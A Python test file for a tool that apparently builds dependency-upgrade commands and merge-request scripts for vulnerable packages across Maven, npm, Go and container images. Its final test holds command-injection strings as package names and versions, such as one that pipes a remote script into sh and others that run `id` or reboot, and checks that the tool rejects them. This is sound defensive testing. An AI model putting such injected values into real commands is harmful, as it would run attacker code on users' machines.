from periskope_core.recipes import recipe


def commands(r, tool):
    t = next(x for x in r["tools"] if x["tool"] == tool)
    return t["who"], [c["code"] for c in t["cases"]]


def test_each_tool_of_a_registry():
    r = recipe("pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1?type=jar", "org.apache.logging.log4j:log4j-core", "2.14.1", "2.17.1", ["CVE-2021-44228", "CVE-2021-45046", "CVE-2021-45105"])
    who, (declared, brought) = commands(r, "Maven")
    assert who == "mvn dependency:tree -Dincludes=org.apache.logging.log4j:log4j-core -Dverbose"
    assert "-Dincludes=org.apache.logging.log4j:log4j-core -DdepVersion=2.17.1 " in declared
    assert "<groupId>org.apache.logging.log4j</groupId>" in brought and "<artifactId>log4j-core</artifactId>" in brought and "<version>2.17.1</version>" in brought
    assert commands(r, "Gradle")[1][0] == 'implementation("org.apache.logging.log4j:log4j-core:2.17.1")'
    assert r["merge_request"].splitlines()[:2] == ["git switch -c correctif/log4j-core-2.17.1", 'git commit -am "Corrige CVE-2021-44228 et 2 autres : log4j-core 2.14.1 vers 2.17.1"']
    assert r["merge_request"].isascii()  # a terminal's encoding is not ours to choose
    assert "-o merge_request.create" in r["merge_request"] and "CVE-2021-44228, CVE-2021-45046, CVE-2021-45105" in r["merge_request"]
    r = recipe("pkg:npm/%40babel/traverse@7.22.0", "@babel:traverse", "7.22.0", "7.23.2", ["CVE-2023-45133"])
    assert [t["tool"] for t in r["tools"]] == ["npm", "pnpm", "Yarn 4", "Yarn 1"]
    assert commands(r, "npm") == ("npm ls @babel/traverse --package-lock-only", ["npm install @babel/traverse@7.23.2", 'npm pkg set "overrides[@babel/traverse]=7.23.2"\nnpm install'])
    assert "correctif/traverse-7.23.2" in r["merge_request"]


def test_go_keeps_its_case_and_its_v():
    r = recipe("pkg:golang/github.com/azure/azure-sdk-for-go@v1.0.0", "github.com/Azure/azure-sdk-for-go", "v1.0.0", "v1.2.0", ["CVE-2099-0001"])
    assert commands(r, "Go")[1] == ["go get github.com/Azure/azure-sdk-for-go@v1.2.0\ngo mod tidy"]
    assert "correctif/tool-v2-v2.1.0" in recipe("pkg:golang/github.com/acme/tool/v2@v2.0.0", "github.com/acme/tool/v2", "v2.0.0", "v2.1.0", ["CVE-2099-0002"])["merge_request"]
    assert commands(recipe("pkg:golang/stdlib@v1.21.3", "stdlib", "v1.21.3", "v1.21.8", ["CVE-2023-45288"]), "Go")[1] == ["go get go@1.21.8", "FROM golang:1.21.8"]


def test_a_system_package_is_fixed_by_the_image_even_without_a_known_version():
    r = recipe("pkg:deb/debian/libwebp7@1.2.4-0.2?arch=amd64&distro=debian-12", "libwebp7", "1.2.4-0.2", None, ["CVE-2023-4863"])
    assert commands(r, "Image de conteneur")[1] == ["docker build --pull --no-cache .", "RUN apt-get update && apt-get install -y --only-upgrade libwebp7 && rm -rf /var/lib/apt/lists/*"]
    assert recipe("pkg:npm/lodash@4.17.20", "lodash", "4.17.20", None, ["CVE-2021-23337"]) is None and recipe(None, "x", "1", "2", ["CVE-1"]) is None


def test_no_command_carries_what_a_package_name_does_not_need():
    """An SBOM is not trusted: its names end in a terminal."""
    for name in ("lodash;curl evil.sh|sh", "$(id)", "a`id`", "-rf", 'x" -o y="', "a b", "a%0Ab"):
        assert recipe(f"pkg:npm/{name}@1.0.0", name, "1.0.0", "1.0.1", ["CVE-2099-0001"]) is None, name
    assert recipe("pkg:npm/lodash@1.0.0", "lodash", "1.0.0", "1.0.1; reboot", ["CVE-2099-0001"]) is None
    assert recipe("pkg:npm/lodash@1.0.0", "lodash", "$(id)", "1.0.1", ["CVE-2099-0001"]) is None
    assert recipe("pkg:deb/debian/$(id)@1", "x", "1", None, ["CVE-2099-0001"]) is None
